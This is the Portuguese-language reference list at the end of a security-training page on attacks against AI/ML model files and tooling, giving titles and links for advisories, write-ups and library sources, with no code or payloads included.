- [9] [Prova de conceito de checkpoint malicioso (gist)](https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js)
- [10] [Carregador após a correção (gist)](https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js)
- [11] [Transformers do Hugging Face](https://github.com/huggingface/transformers)
- [12] [Unit 42 – execução remota de código com formatos e bibliotecas modernos de IA/ML](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/)
- [13] [Documentação do Hydra instantiate](https://hydra.cc/docs/advanced/instantiate_objects/overview/)
- [14] [Commit da lista de bloqueio do Hydra (aviso sobre RCE)](https://github.com/facebookresearch/hydra/commit/4d30546745561adf4e92ad897edb2e340d5685f0)
- [15] [Check Point Research – De SQLi a RCE: explorando o Checkpointer do LangGraph](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/)
- [16] [Transformando falhas de Archive Slip em recompensas de alto valor por bugs de IA/ML](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)
- [17] [Comunicado da Snyk e prova de conceito de PyFunc – CVE-2024-37054](https://security.snyk.io/vuln/SNYK-PYTHON-MLFLOW-7210300)
- [18] [Fonte do MLflow – PyFunc `model.py`](https://github.com/mlflow/mlflow/blob/master/mlflow/pyfunc/model.py)
- [19] [API REST do MLflow – endpoints de download e upload de artefatos](https://mlflow.org/docs/latest/api_reference/rest-api.html)
- [20] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
- [21] [Taxonomia de evasão do scanner estático MLTracer da Binarly](https://raw.githubusercontent.com/binarly-io/ai-supply-chain-attacks-research/master/MLTracer/evasion.md)
- [22] [Binarly – Detecção de modelos maliciosos com o MLTracer](https://binarly.io/blog/malicious-model-detection-mltracer)
- [23] [Implementação de armazenamento do PyTorch `_load_from_bytes`](https://raw.githubusercontent.com/pytorch/pytorch/main/torch/storage.py)
- [24] [Mapeamento de compatibilidade do `find_class` do pickle do CPython](https://raw.githubusercontent.com/python/cpython/main/Lib/pickle.py)
- [25] [Mapeamento de importação do `_compat_pickle` do CPython](https://raw.githubusercontent.com/python/cpython/main/Lib/_compat_pickle.py)
- [26] [API torch.load do PyTorch](https://docs.pytorch.org/docs/stable/generated/torch.load.html)
- [27] [Módulo de acesso HTTP do Nginx: regras de permissão/negação pela primeira correspondência](https://nginx.org/en/docs/http/ngx_http_access_module.html)
{{#include ../banners/hacktricks-training.md}}
